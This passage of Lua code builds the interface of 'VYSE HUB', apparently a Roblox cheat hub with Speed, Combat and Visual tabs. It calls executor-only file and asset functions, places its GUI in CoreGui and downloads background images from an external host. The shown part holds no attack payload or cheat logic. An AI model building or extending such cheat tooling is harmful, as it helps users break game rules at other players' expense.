	input.Position = UDim2.new(0.5, 0, 0.5, -10)
	input.BackgroundColor3 = Color3.fromRGB(20, 20, 24)
	input.BorderSizePixel = 0
	input.Text = ""
	input.TextColor3 = Color3.fromRGB(255, 255, 255)
	input.TextSize = 10
	input.Font = Enum.Font.FredokaOne
	input.AutoButtonColor = false
	Instance.new("UICorner", input).CornerRadius = UDim.new(0, 6)
	input.Activated:Connect(function()
	cycleSlotAnimation(key, input)
	end)
	animationFieldRefs[key] = input
	end
	local infoLabel = Instance.new("TextLabel", animationsSection)
	infoLabel.Size = UDim2.new(1, 0, 0, 24)
	infoLabel.BackgroundTransparency = 1
	infoLabel.Text = "Master: turn all animations on or off. Click an animation to cycle to the next one."
	infoLabel.TextColor3 = Color3.fromRGB(120, 170, 220)
	infoLabel.TextSize = 10
	infoLabel.Font = Enum.Font.FredokaOne
	infoLabel.TextXAlignment = Enum.TextXAlignment.Left
	loadAnimationPresetIntoFields(selectedAnimationPresetName)
	if _G.__savedAnimations then
	for k, savedVal in pairs(_G.__savedAnimations) do
	if Anims[k] ~= nil then
	Anims[k] = savedVal
	local box = animationFieldRefs[k]
	if box then box.Text = animDisplayName(savedVal) end
	end
	end
	_G.__savedAnimations = nil
	end
    local toggleBtn = nil
    _G.__toggleBtn = nil
	local panelScale = Instance.new("UIScale", Panel)
	local function getGuiScale()
		return math.clamp(tonumber(_G.__ExoticGuiScale) or 1, 0.50, 1.50)
	end
	panelScale.Scale = getGuiScale()
	_G.__ExoticPanelScale = panelScale
	_G.__ExoticApplyGuiScale = function(value)
		local size = tonumber(value)
		if not size or size ~= size or math.abs(size) == math.huge then
			return getGuiScale()
		end
		size = math.clamp(math.floor(size * 100 + 0.5) / 100, 0.50, 1.50)
		_G.__ExoticGuiScale = size
		if panelScale and panelScale.Parent then
			panelScale.Scale = size
		end
		pcall(function()
			if type(saveConfig) == "function" then saveConfig() end
		end)
		return size
	end
	local panelVisible = toggleStates["Toggle UI"] ~= false
	if type(_G.__ExoticPanelVisible) == "boolean" then
	panelVisible = _G.__ExoticPanelVisible
	end
	if toggleStates["Toggle UI"] ~= panelVisible then toggleStates["Toggle UI"] = panelVisible end
	if toggleVisualUpdaters["Toggle UI"] then toggleVisualUpdaters["Toggle UI"]() end
	local _panelAnimating = false
	local _toggleUIDebounce = false
	local miniPanel = nil
	local miniSubtitle = nil
	function setPanelVisible(show)
	show = show == true
	_G.__ExoticPanelVisible = show
	toggleStates["Toggle UI"] = show
	if Panel.Visible == show then
	panelVisible = show
	if miniPanel then miniPanel.Visible = not show end
	if miniSubtitle then miniSubtitle.Visible = not show end
	saveConfig()
	return
	end
	if _panelAnimating or _toggleUIDebounce then return end
	_toggleUIDebounce = true
	task.delay(0.4, function() _toggleUIDebounce = false end)
	panelVisible = show
	if show then
	Panel.Visible = true
	if miniPanel then miniPanel.Visible = false end
	if miniSubtitle then miniSubtitle.Visible = false end
	local base = getGuiScale()
	panelScale.Scale = base * 0.92
	Panel.BackgroundTransparency = 1
	TweenService:Create(panelScale, TweenInfo.new(0.22, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {Scale = base}):Play()
	TweenService:Create(Panel, TweenInfo.new(0.18, Enum.EasingStyle.Quad), {BackgroundTransparency = 1}):Play()
	else
	_panelAnimating = true
	local base = getGuiScale()
	local origPos = Panel.Position
	local slideDist = Panel.AbsolutePosition.X + math.max(Panel.AbsoluteSize.X, Panel.Size.X.Offset * (panelScale.Scale or 1)) + 60
	TweenService:Create(Panel, TweenInfo.new(0.34, Enum.EasingStyle.Quart, Enum.EasingDirection.In), {
	Position = UDim2.new(origPos.X.Scale, origPos.X.Offset - slideDist, origPos.Y.Scale, origPos.Y.Offset)
	}):Play()
	task.delay(0.36, function()
	Panel.Visible = false
	Panel.Position = origPos
	if miniPanel then miniPanel.Visible = true end
	if miniSubtitle then miniSubtitle.Visible = true end
	panelScale.Scale = getGuiScale()
	Panel.BackgroundTransparency = 1
	_panelAnimating = false
	end)
	end
	if toggleVisualUpdaters["Toggle UI"] then toggleVisualUpdaters["Toggle UI"]() end
	saveConfig()
	end
	Panel.Visible = false
	_G.__setPanelVisible = setPanelVisible
	FeatureToggles["Toggle UI"] = function()
	setPanelVisible(not Panel.Visible)
	end
	savedMenuPos = _G["_ExoticHub_UI_MenuPos"]
	if _G.__ExoticRealMobile then
		Panel.Position = UDim2.new(0.5, -math.floor(_L.PANEL_W / 2), 0.5, -math.floor(_L.PANEL_H / 2))
	elseif savedMenuPos then
		local placedMenuPos = Vector2.new(placeInsideViewport(Panel, 0, savedMenuPos.x, 0, savedMenuPos.y))
		Panel.Position = UDim2.new(0, placedMenuPos.X, 0, placedMenuPos.Y)
	else
		Panel.Position = UDim2.new(1, -_L.PANEL_W - 20, 0.5, -_L.PANEL_H/2)
	end
	Panel.Visible = false
	toggleStates["Toggle UI"] = panelVisible
	_G.__ExoticPanelVisible = panelVisible
	if miniPanel then miniPanel.Visible = not panelVisible end
	if miniSubtitle then miniSubtitle.Visible = not panelVisible end
	;(function()
	_G.__ExoticModernGuiActive = true
	local themesPanel = ScreenGui:FindFirstChild("MainThemesPanel")
	if themesPanel then themesPanel:Destroy() end
	if FPSLabel then FPSLabel.Parent = ScreenGui end
	if PingLabel then PingLabel.Parent = ScreenGui end
	for _, child in ipairs(Panel:GetChildren()) do
		if child ~= panelScale then child:Destroy() end
	end
	local userInputService = game:GetService("UserInputService")
	local tweenService     = game:GetService("TweenService")
	local runService       = game:GetService("RunService")
	local lighting         = game:GetService("Lighting")
	local coreGui          = game:GetService("CoreGui")
	local GUI_NAME          = "VestUI"
	local BLUR_PART_NAME    = "VestBlurPart"
	local DOF_NAME          = "VestDOF"
	local BLUR_DEPTH        = 1
	local BLUR_TRANSPARENCY = 1
	local BLUR_INSET        = 6
	-- Panel proportions (slightly bigger) + smooth motion
	local _isMob = (_G.__ExoticRealMobile == true) or (_G.__VYSE_Platform == "mobile")
	_G["_AwokenHub_UI_W"] = _isMob and 360 or 420
	local WINDOW_WIDTH      = _isMob and 360 or 420
	local WINDOW_HEIGHT     = math.max(_isMob and 600 or 700, tonumber(_G["_AwokenHub_UI_H"]) or (_isMob and 620 or 720))
	local HEADER_HEIGHT     = _isMob and 176 or 186
	local FOOTER_HEIGHT     = 0
	local GLASS_TRANSPARENCY = 0
	local FAST   = TweenInfo.new(0.14, Enum.EasingStyle.Quad,  Enum.EasingDirection.Out)
	local MEDIUM = TweenInfo.new(0.26, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
	local POP    = TweenInfo.new(0.38, Enum.EasingStyle.Back,  Enum.EasingDirection.Out)
	local TAB_IN  = TweenInfo.new(0.32, Enum.EasingStyle.Back, Enum.EasingDirection.Out)
	local TAB_OUT = TweenInfo.new(0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.In)
	local PILL    = TweenInfo.new(0.24, Enum.EasingStyle.Back, Enum.EasingDirection.Out)
	-- Mobile buttons stay readable / tappable
	local _CTRL_SCALE = _isMob and 0.94 or 1.0
	local ACCENTS = {
		Color3.fromRGB(255, 255, 255),
		Color3.fromRGB(220, 220, 228),
		Color3.fromRGB(190, 192, 202),
		Color3.fromRGB(245, 245, 248),
		Color3.fromRGB(165, 168, 180),
	}
	local THEME = {
		row       = Color3.fromRGB(18, 18, 21),
		field     = Color3.fromRGB(27, 27, 32),
		stroke    = Color3.fromRGB(105, 107, 116),
		text      = Color3.fromRGB(250, 250, 252),
		subText   = Color3.fromRGB(168, 170, 180),
		switchOff = Color3.fromRGB(48, 48, 56),
		tabActive = Color3.fromRGB(245, 245, 250),
		accent    = Color3.fromRGB(255, 255, 255),
		switchOn  = Color3.fromRGB(255, 255, 255),
	}
	local BLAND = {
		background      = Color3.fromRGB(7, 7, 9),
		transparency    = 0,
		row             = Color3.fromRGB(15, 15, 18),
		rowTransparency = 0.02,
		stroke          = Color3.fromRGB(78, 79, 87),
	}
	local Vest = {
		clearMode      = false,
		blurEnabled   = false,
		glassFrames    = {},
		shades         = {},
		rows           = {},
		modeListeners  = {},
		config         = {},
		tabs           = {},
		binds          = {},
		connections    = {},
		accentListeners = {},
		accentIndex    = 2,
		listening      = false,
		minimized      = false,
		visible        = false,
		currentTab     = nil,
	}
	local function create(className, properties, parent)
		local instance = Instance.new(className)
		for key, value in pairs(properties) do
			instance[key] = value
		end
		if className == "UIGradient" and properties.Color and not properties.Transparency then
			table.insert(Vest.shades, instance)
		end
		instance.Parent = parent
		return instance
	end
	local function addCorner(parent, radius)
		create("UICorner", { CornerRadius = UDim.new(0, radius) }, parent)
	end
	local function addStroke(parent, color, thickness, transparency)
		return create("UIStroke", {
			Color = color, Thickness = thickness,
			Transparency = transparency,
			ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
		}, parent)
	end
	local function addGloss(parent, radius, strength)
		local gloss = create("Frame", {
			Name = "Gloss", Size = UDim2.new(1, 0, 0.55, 0),
			BackgroundColor3 = Color3.new(1, 1, 1), BorderSizePixel = 0,
		}, parent)
		addCorner(gloss, radius)
		create("UIGradient", { Transparency = NumberSequence.new(strength, 1), Rotation = 90 }, gloss)
		table.insert(Vest.glassFrames, gloss)
	end
	local function tween(instance, goal, info)
		tweenService:Create(instance, info or FAST, goal):Play()
	end
	local function track(connection)
		table.insert(Vest.connections, connection)
	end
	local function addPress(button)
			local bgImage = create("ImageLabel", {
				Name = "AwokenButtonBackground", Size = UDim2.fromScale(1, 1),
				BackgroundTransparency = 1, Image = "", ImageTransparency = 0.22,
				ScaleType = Enum.ScaleType.Crop, ZIndex = 150,
			}, button)
			addCorner(bgImage, 10)
			local function refreshAwokenButtonBackground()
				local asset = type(_G.__AwokenGetBackgroundAsset) == "function" and _G.__AwokenGetBackgroundAsset() or nil
				local enabled = _G.__AwokenBackgroundOnButtons == true and type(asset) == "string" and asset ~= ""
				bgImage.Image = enabled and asset or ""
				bgImage.Visible = enabled
				button.BackgroundTransparency = enabled and 0.18 or 0.08
			end
			refreshAwokenButtonBackground()
			if type(_G.__AwokenRegisterButtonRefresh) == "function" then _G.__AwokenRegisterButtonRefresh(refreshAwokenButtonBackground) end
		local scale = create("UIScale", { Scale = 1 }, button)
		local function release() tween(scale, { Scale = 1 }, POP) end
		button.MouseButton1Down:Connect(function() tween(scale, { Scale = 0.93 }, FAST) end)
		button.MouseButton1Up:Connect(release)
		button.MouseLeave:Connect(release)
	end
	local guiParent = Player:WaitForChild("PlayerGui")
	if guiParent:FindFirstChild(GUI_NAME) then guiParent[GUI_NAME]:Destroy() end
	if lighting:FindFirstChild(DOF_NAME) then lighting[DOF_NAME]:Destroy() end
	local camera = workspace.CurrentCamera
	if camera:FindFirstChild(BLUR_PART_NAME) then camera[BLUR_PART_NAME]:Destroy() end
	local dof = create("DepthOfFieldEffect", {
		Name = DOF_NAME, Enabled = false, FarIntensity = 0,
		NearIntensity = 1, FocusDistance = 51.6, InFocusRadius = 50,
	}, lighting)
	local blurPart = create("Part", {
		Name = BLUR_PART_NAME, Anchored = true, CanCollide = false,
		CanQuery = false, CanTouch = false, CastShadow = false,
		Material = Enum.Material.Glass, Color = Color3.fromRGB(10, 10, 14),
		Transparency = 1, Size = Vector3.new(1, 1, 0.01),
	}, camera)
	local vestScreenGui = create("ScreenGui", {
		Name = GUI_NAME, ResetOnSpawn = false,
		ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
		IgnoreGuiInset = true, DisplayOrder = 100000, Enabled = true,
	}, guiParent)
	pcall(function()
		local cg = game:GetService("CoreGui")
		if cg then vestScreenGui.Parent = cg end
	end)
	if not vestScreenGui.Parent then vestScreenGui.Parent = guiParent end
	local toastHolder = create("Frame", {
		AnchorPoint = Vector2.new(0.5, 1),
		Position = UDim2.new(0.5, 0, 1, -24),
		Size = UDim2.fromOffset(260, 220),
		BackgroundTransparency = 1,
	}, vestScreenGui)
	create("UIListLayout", {
		VerticalAlignment = Enum.VerticalAlignment.Bottom,
		HorizontalAlignment = Enum.HorizontalAlignment.Center,
		Padding = UDim.new(0, 6),
	}, toastHolder)
	local function notify(text)
		-- skip toggle on/off spam toasts
		local low = string.lower(tostring(text or ""))
		if low:find(" enabled", 1, true) or low:find(" disabled", 1, true) then
			return
		end
		local toast = create("Frame", {
			Size = UDim2.fromOffset(240, 0),
			BackgroundColor3 = Color3.fromRGB(20, 20, 28),
			BackgroundTransparency = 0.15, BorderSizePixel = 0,
			ClipsDescendants = true,
		}, toastHolder)
		addCorner(toast, 10)
		addStroke(toast, THEME.stroke, 1, 0.4)
		addGloss(toast, 10, 0.88)
		table.remove(Vest.glassFrames)
		local bar = create("Frame", {
			Position = UDim2.fromOffset(8, 7),
			Size = UDim2.new(0, 3, 1, -14),
			BackgroundColor3 = THEME.accent, BorderSizePixel = 0,
		}, toast)
		addCorner(bar, 2)
		create("TextLabel", {
			Position = UDim2.fromOffset(20, 0),
			Size = UDim2.new(1, -28, 0, 32),
			BackgroundTransparency = 1, Text = text,
			TextSize = 12, Font = Enum.Font.FredokaOne,
			TextColor3 = Color3.fromRGB(255, 255, 255), TextXAlignment = Enum.TextXAlignment.Left,
		}, toast)
		tween(toast, { Size = UDim2.fromOffset(240, 32) }, POP)
		task.delay(1.6, function()
			tween(toast, { Size = UDim2.fromOffset(240, 0), BackgroundTransparency = 1 })
			task.wait(0.2); toast:Destroy()
		end)
	end
	local main = create("Frame", {
		Name = "Main",
		Size = UDim2.fromOffset(WINDOW_WIDTH, WINDOW_HEIGHT),
		Position = UDim2.new(0.5, -WINDOW_WIDTH / 2, 0.5, -WINDOW_HEIGHT / 2),
		AnchorPoint = Vector2.new(0.5, 0.5),
		BackgroundColor3 = Color3.new(1, 1, 1),
		BackgroundTransparency = 1, BorderSizePixel = 0,
		ClipsDescendants = true, Visible = false,
	}, vestScreenGui)
	main.Position = UDim2.fromScale(0.5, 0.5)
	addCorner(main, 30)
	local vestBackground = create("Frame", {
		Name = "VYSEHUBSurface", Size = UDim2.fromScale(1, 1),
		BackgroundColor3 = Color3.fromRGB(10, 10, 12),
		BackgroundTransparency = 0, BorderSizePixel = 0, ZIndex = 0,
	}, main)
	addCorner(vestBackground, 30)
	local panelBackgroundImage = create("ImageLabel", {
		Name = "SelectedPanelBackground", Size = UDim2.fromScale(1, 1),
		BackgroundTransparency = 1, Image = "", ImageTransparency = 0.10,
		ScaleType = Enum.ScaleType.Crop, Visible = false, ZIndex = 0,
	}, main)
	addCorner(panelBackgroundImage, 30)
	local panelBackgroundOptions = {
		{name = "Photo 1", url = "https://files.catbox.moe/meu1vu.jpeg", file = "VYSEHUBBackground1.jpeg"},
		{name = "Photo 2", url = "https://files.catbox.moe/n8l4al.jpeg", file = "VYSEHUBBackground2.jpeg"},
	}
	local panelBackgroundAssets, selectedPanelBackground = {}, 0
	local BACKGROUND_SETTINGS_FILE = "VYSEHUBBackgroundSettings.json"
	local savedBackgroundSettings = {}
	pcall(function()
		if type(isfile) == "function" and isfile(BACKGROUND_SETTINGS_FILE) and type(readfile) == "function" then
			local decoded = game:GetService("HttpService"):JSONDecode(readfile(BACKGROUND_SETTINGS_FILE))
			if type(decoded) == "table" then savedBackgroundSettings = decoded end
		end
	end)
	local savedBackgroundIndex = tonumber(savedBackgroundSettings.index) or 0
	local savedCustomBackgroundUrl = tostring(savedBackgroundSettings.customUrl or "")
	local function saveBackgroundSettings()
		pcall(function()
			if type(writefile) ~= "function" then return end
			local payload = { index = selectedPanelBackground, customUrl = savedCustomBackgroundUrl }
			writefile(BACKGROUND_SETTINGS_FILE, game:GetService("HttpService"):JSONEncode(payload))
		end)
	end
	local function loadPanelBackground(option)
		if panelBackgroundAssets[option.file] then return panelBackgroundAssets[option.file] end
		local ok, asset = pcall(function()
			if type(isfile) ~= "function" or type(writefile) ~= "function" then return nil end
			local assetGetter = type(getcustomasset) == "function" and getcustomasset or getsynasset
			if type(assetGetter) ~= "function" then return nil end
			if not isfile(option.file) then
				local data = game:HttpGet(option.url)
				if type(data) ~= "string" or #data < 1000 then return nil end
				writefile(option.file, data)
			end
			return assetGetter(option.file)
		end)
		if ok and type(asset) == "string" and asset ~= "" then
			panelBackgroundAssets[option.file] = asset
			return asset
		end
		return nil
	end
	local function applyPanelBackground(index)
		index = math.clamp(tonumber(index) or 0, 0, #panelBackgroundOptions)
		selectedPanelBackground = index
		local option = panelBackgroundOptions[index]
		if option and not tostring(option.file):match("^VYSEHUBCustomBackground_") then
			savedCustomBackgroundUrl = ""
		end
		local asset = option and loadPanelBackground(option) or nil
		if asset then
			panelBackgroundImage.Image = asset
			panelBackgroundImage.Visible = true
			_G.__VYSEHUBPanelBackground = asset
		end
		_G.__VYSEHUBPanelBackgroundIndex = index
		saveBackgroundSettings()
	end
	task.spawn(function()
		for _, option in ipairs(panelBackgroundOptions) do pcall(loadPanelBackground, option) end
	end)

	local surfaceStroke = addStroke(vestBackground, Color3.fromRGB(94, 95, 104), 1.2, 0.18)
	local surfaceAccent = create("Frame", {
		Name = "TopAccent", Position = UDim2.fromOffset(18, 0),
		Size = UDim2.new(1, -36, 0, 2),
		BackgroundColor3 = Color3.fromRGB(245, 245, 248),
		BorderSizePixel = 0, ZIndex = 2,
	}, vestBackground)
	addCorner(surfaceAccent, 2)
	local function applyAwokenLiveGuiBackground()
		vestBackground.BackgroundColor3 = Color3.fromRGB(10, 10, 12)
		vestBackground.BackgroundTransparency = 0.05
		vestBackground.Visible = true
	end
	_G.__AwokenApplyLiveGuiBackground = applyAwokenLiveGuiBackground
	local vestShade = create("Frame", {
		Name = "VestBackgroundShade", Size = UDim2.fromScale(1, 1), BackgroundColor3 = Color3.new(0, 0, 0),
		BackgroundTransparency = 0, BorderSizePixel = 0, ZIndex = 0,
	}, main)
	addCorner(vestShade, 30)
	create("UIGradient", {
		Transparency = NumberSequence.new({
			NumberSequenceKeypoint.new(0, 0.38),
			NumberSequenceKeypoint.new(0.45, 0.86),
			NumberSequenceKeypoint.new(1, 0.48),
		}),
		Rotation = 90,
	}, vestShade)
	local mainScale = create("UIScale", { Scale = _isMob and 0.96 or 0.92 }, main)
	local function fitScale()
		local camera = workspace.CurrentCamera
		local viewport = camera and camera.ViewportSize or Vector2.new(1280, 720)
		local w = _G["_AwokenHub_UI_W"] or WINDOW_WIDTH
		local h = _G["_AwokenHub_UI_H"] or WINDOW_HEIGHT
		return math.clamp(math.min((viewport.X - 8) / w, (viewport.Y - 16) / h), 0.4, 1)
	end
	create("UIGradient", {
		Color = ColorSequence.new(Color3.fromRGB(16, 13, 20), Color3.fromRGB(7, 7, 10)),
		Rotation = 90,
	}, main)
	local rimStroke = addStroke(main, Color3.new(1, 1, 1), 1.6, 0.15)
	local rimGradient = create("UIGradient", {}, rimStroke)
	local function updateRim()
		rimGradient.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0,   Color3.fromRGB(80, 80, 96)),
			ColorSequenceKeypoint.new(0.5, THEME.accent),
			ColorSequenceKeypoint.new(1,   Color3.fromRGB(80, 80, 96)),
		})
	end
	updateRim()
	table.insert(Vest.accentListeners, updateRim)
	local sheen = create("Frame", {
		Size = UDim2.fromScale(1, 1), BackgroundColor3 = Color3.new(1, 1, 1), BackgroundTransparency = 1, BorderSizePixel = 0,
	}, main)
	addCorner(sheen, 30)
	table.insert(Vest.glassFrames, sheen)
	create("UIGradient", {
		Transparency = NumberSequence.new({
			NumberSequenceKeypoint.new(0, 1),
			NumberSequenceKeypoint.new(0.5, 0.94),
			NumberSequenceKeypoint.new(1, 1),
		}), Rotation = 35,
	}, sheen)
	local canvas = create("Frame", {
		Name = "Canvas", Size = UDim2.fromScale(1, 1),
		BackgroundTransparency = 1,
	}, main)
	local header = create("Frame", {
		Name = "Header", Size = UDim2.new(1, 0, 0, HEADER_HEIGHT),
		BackgroundTransparency = 1,
	}, canvas)

	-- Clean white title
	local title = create("TextLabel", {
		AnchorPoint = Vector2.new(0, 0),
		Position = UDim2.fromOffset(18, 12),
		Size = UDim2.new(1, -80, 0, 40),
		BackgroundTransparency = 1,
		Text = "VYSE",
		TextSize = _isMob and 30 or 36,
		Font = Enum.Font.GothamBlack,
		TextColor3 = Color3.fromRGB(255, 255, 255),
		TextXAlignment = Enum.TextXAlignment.Left,
		TextYAlignment = Enum.TextYAlignment.Center,
		TextScaled = false,
		TextWrapped = false,
		ZIndex = 6,
	}, header)
	local titleSub = create("TextLabel", {
		Position = UDim2.fromOffset(18, 48),
		Size = UDim2.fromOffset(120, 16),
		BackgroundTransparency = 1,
		Text = "HUB",
		TextSize = _isMob and 12 or 13,
		Font = Enum.Font.GothamBold,
		TextColor3 = Color3.fromRGB(200, 200, 210),
		TextXAlignment = Enum.TextXAlignment.Left,
		ZIndex = 6,
	}, header)

	local minBtn = create("TextButton", {
		Name = "Minimize",
		AnchorPoint = Vector2.new(1, 0),
		Position = UDim2.new(1, -14, 0, 14),
		Size = UDim2.fromOffset(_isMob and 32 or 30, _isMob and 32 or 30),
		BackgroundColor3 = Color3.fromRGB(22, 22, 28),
		BorderSizePixel = 0,
		Text = "−",
		TextSize = _isMob and 16 or 18,
		Font = Enum.Font.GothamBold,
		TextColor3 = Color3.fromRGB(240, 240, 245),
		AutoButtonColor = false,
		ZIndex = 8,
	}, header)
	addCorner(minBtn, 999) -- circle like Malware
	addStroke(minBtn, Color3.fromRGB(60, 60, 70), 1.15, 0.35)
	-- soft press
	minBtn.MouseEnter:Connect(function()
		tween(minBtn, { BackgroundColor3 = Color3.fromRGB(36, 36, 44) }, FAST)
	end)
	minBtn.MouseLeave:Connect(function()
		tween(minBtn, { BackgroundColor3 = Color3.fromRGB(22, 22, 28) }, FAST)
	end)
	-- Minimize uses the same slide-close as the open/close button
	minBtn.MouseButton1Click:Connect(function()
		local closer = _G.__VYSEHUBSetVisible
		if type(closer) == "function" then
			closer(false)
		elseif type(_G.__VYSEHUBToggleUI) == "function" and main and main.Visible then
			_G.__VYSEHUBToggleUI()
		elseif main then
			main.Visible = false
		end
	end)

	-- TABS — close under title
	local tabBar = create("Frame", {
		Name = "TabBar",
		Position = UDim2.fromOffset(12, _isMob and 74 or 78),
		Size = UDim2.new(1, -24, 0, _isMob and 44 or 46),
		BackgroundColor3 = Color3.fromRGB(14, 14, 18),
		BackgroundTransparency = 0.15,
		BorderSizePixel = 0,
		ClipsDescendants = true,
	}, header)
	addCorner(tabBar, 14)
	addStroke(tabBar, Color3.fromRGB(70, 70, 80), 1.1, 0.35)
	create("UIGradient", {
		Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(28, 28, 36)),
			ColorSequenceKeypoint.new(0.5, Color3.fromRGB(18, 18, 24)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(24, 24, 32)),
		}),
		Rotation = 90,
	}, tabBar)

	create("UIListLayout", {
		FillDirection = Enum.FillDirection.Horizontal,
		HorizontalAlignment = Enum.HorizontalAlignment.Center,
		VerticalAlignment = Enum.VerticalAlignment.Center,
		Padding = UDim.new(0, 4),
		SortOrder = Enum.SortOrder.LayoutOrder,
	}, tabBar)
	create("UIPadding", {
		PaddingLeft = UDim.new(0, 5),
		PaddingRight = UDim.new(0, 5),
		PaddingTop = UDim.new(0, 4),
		PaddingBottom = UDim.new(0, 4),
	}, tabBar)

	Vest.tabButtons = {}
	Vest.tabOrder = {"Speed", "Combat", "Visual", "Settings", "Keys"}

	-- White active pill
	local ACTIVE_BG = Color3.fromRGB(245, 245, 250)
	local ACTIVE_TX = Color3.fromRGB(12, 12, 16)
	local INACTIVE_TX = Color3.fromRGB(170, 170, 180)

	function Vest.styleTabButton(btn, active, animate)
		if not btn then return end
		local stroke = btn:FindFirstChild("UIStroke")
		local grad = btn:FindFirstChild("TabGrad")
		local pillScale = btn:FindFirstChild("PillScale")
		if not pillScale then
			pillScale = Instance.new("UIScale")
			pillScale.Name = "PillScale"
			pillScale.Scale = 1
			pillScale.Parent = btn
		end
		-- set text color IMMEDIATELY so it never flashes white on a white pill
		if active then
			btn.TextColor3 = ACTIVE_TX
			btn.BackgroundColor3 = ACTIVE_BG
			if grad then grad.Enabled = true end
			if animate then
				pillScale.Scale = 0.88
				tween(pillScale, { Scale = 1 }, PILL)
				tween(btn, { BackgroundTransparency = 0 }, PILL)
				if stroke then tween(stroke, { Transparency = 0.2, Color = Color3.fromRGB(230, 230, 240) }, PILL) end
			else
				pillScale.Scale = 1
				btn.BackgroundTransparency = 0
				if stroke then stroke.Transparency = 0.2; stroke.Color = Color3.fromRGB(230, 230, 240) end
			end
		else
			btn.TextColor3 = INACTIVE_TX
			if animate then
				tween(pillScale, { Scale = 1 }, TAB_OUT)
				tween(btn, { BackgroundTransparency = 1 }, TAB_OUT)
				if stroke then tween(stroke, { Transparency = 1 }, TAB_OUT) end
			else
				pillScale.Scale = 1
				btn.BackgroundTransparency = 1
				if stroke then stroke.Transparency = 1 end
			end
			if grad then grad.Enabled = false end
		end
	end

	local tabCount = #Vest.tabOrder
	for i, tabName in ipairs(Vest.tabOrder) do
		local btn = create("TextButton", {
			Name = tabName .. "Tab",
			Size = UDim2.new(1 / tabCount, -5, 1, 0),
			BackgroundColor3 = ACTIVE_BG,
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			Text = tabName,
			TextSize = 15,
			Font = Enum.Font.GothamBold,
			TextColor3 = INACTIVE_TX,
			AutoButtonColor = false,
			LayoutOrder = i,
			TextTruncate = Enum.TextTruncate.AtEnd,
		}, tabBar)
		addCorner(btn, 10)
		local st = addStroke(btn, Color3.fromRGB(180, 180, 195), 1.2, 1)
		st.Name = "UIStroke"
		create("UIGradient", {
			Name = "TabGrad",
			Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)),
				ColorSequenceKeypoint.new(1, Color3.fromRGB(220, 220, 230)),
			}),
			Rotation = 90,
			Enabled = false,
		}, btn)
		-- mobile: keep tabs readable / larger hit area
		if _isMob then
			btn.TextSize = 13
		end
		Vest.tabButtons[tabName] = btn

		btn.MouseEnter:Connect(function()
			if Vest.currentTab ~= tabName then
				btn.TextColor3 = Color3.fromRGB(200, 200, 210)
			end
		end)
		btn.MouseLeave:Connect(function()
			if Vest.currentTab ~= tabName then
				btn.TextColor3 = INACTIVE_TX
			end
		end)
		btn.MouseButton1Click:Connect(function()
			if type(Vest.selectTab) == "function" then
				Vest.selectTab(tabName)
			end
		end)
	end

	-- SEARCH a few pixels above SPEED (header ends right under this)
	local searchHolder = create("Frame", {
		Name = "SearchHolder",
		Position = UDim2.fromOffset(12, _isMob and 128 or 134),
		Size = UDim2.new(1, -24, 0, _isMob and 36 or 38),
		BackgroundColor3 = Color3.fromRGB(14, 14, 18),
		BackgroundTransparency = 0.1,
		BorderSizePixel = 0,
	}, header)
	addCorner(searchHolder, 12)
	addStroke(searchHolder, Color3.fromRGB(70, 70, 82), 1.1, 0.4)
	create("UIGradient", {
		Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(22, 22, 30)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(14, 14, 18)),
		}),
		Rotation = 90,
	}, searchHolder)

	local searchBox = create("TextBox", {
		Name = "SearchBox",
		Size = UDim2.new(1, -22, 1, 0),
		Position = UDim2.fromOffset(14, 0),
		BackgroundTransparency = 1,
		BorderSizePixel = 0,
		Text = "",
		PlaceholderText = "Search...",
		PlaceholderColor3 = Color3.fromRGB(120, 120, 135),
		TextColor3 = Color3.fromRGB(245, 245, 250),
		TextSize = 14,
		Font = Enum.Font.Gotham,
		TextXAlignment = Enum.TextXAlignment.Left,
		ClearTextOnFocus = false,
	}, searchHolder)
	Vest.searchBox = searchBox

	searchBox:GetPropertyChangedSignal("Text"):Connect(function()
		local q = string.lower(searchBox.Text or "")
		local cur = Vest.currentTab
		if not cur or not Vest.tabs[cur] then return end
		local page = Vest.tabs[cur].page
		for _, child in ipairs(page:GetChildren()) do
			if child:IsA("Frame") then
				local label = nil
				for _, d in ipairs(child:GetDescendants()) do
					if d:IsA("TextLabel") and d.Text and #d.Text > 1 and not d.Text:match("^[%|%s]+$") then
						label = d
						break
					end
				end
				if label then
					child.Visible = (q == "" or string.find(string.lower(label.Text), q, 1, true) ~= nil)
				end
			end
		end
	end)

	local body = create("Frame", {
		Name = "Body", Position = UDim2.fromOffset(0, HEADER_HEIGHT),
		Size = UDim2.new(1, 0, 1, -(HEADER_HEIGHT + FOOTER_HEIGHT)), BackgroundTransparency = 1,
	}, canvas)
	local footer = create("Frame", {
		Name = "ProfileFooter",
		AnchorPoint = Vector2.new(0, 1),
		Position = UDim2.new(0, 0, 1, 0),
		Size = UDim2.new(1, 0, 0, FOOTER_HEIGHT),
		BackgroundTransparency = 1,
		ZIndex = 5, Visible = false,
	}, canvas)
	local profileBar = create("Frame", {
		Name = "ProfileBar",
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.new(0.5, 0, 0.5, 0),
		Size = UDim2.new(1, -24, 0, 46),
		BackgroundColor3 = Color3.fromRGB(14, 14, 18),
		BackgroundTransparency = 0.05,
		BorderSizePixel = 0,
		ZIndex = 6,
	}, footer)
	addCorner(profileBar, 14)
	addStroke(profileBar, Color3.fromRGB(220, 220, 230), 1.2, 0.35)
	local avatarHolder = create("Frame", {
		Name = "AvatarHolder", Size = UDim2.fromOffset(34, 34), Position = UDim2.fromOffset(8, 6),
		BackgroundColor3 = Color3.fromRGB(28, 28, 34), BorderSizePixel = 0, ZIndex = 7,
	}, profileBar)
	addCorner(avatarHolder, 10)
	addStroke(avatarHolder, Color3.fromRGB(240, 240, 245), 1.4, 0.15)
	local avatar = create("ImageLabel", {
		Name = "Avatar", Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, BorderSizePixel = 0,
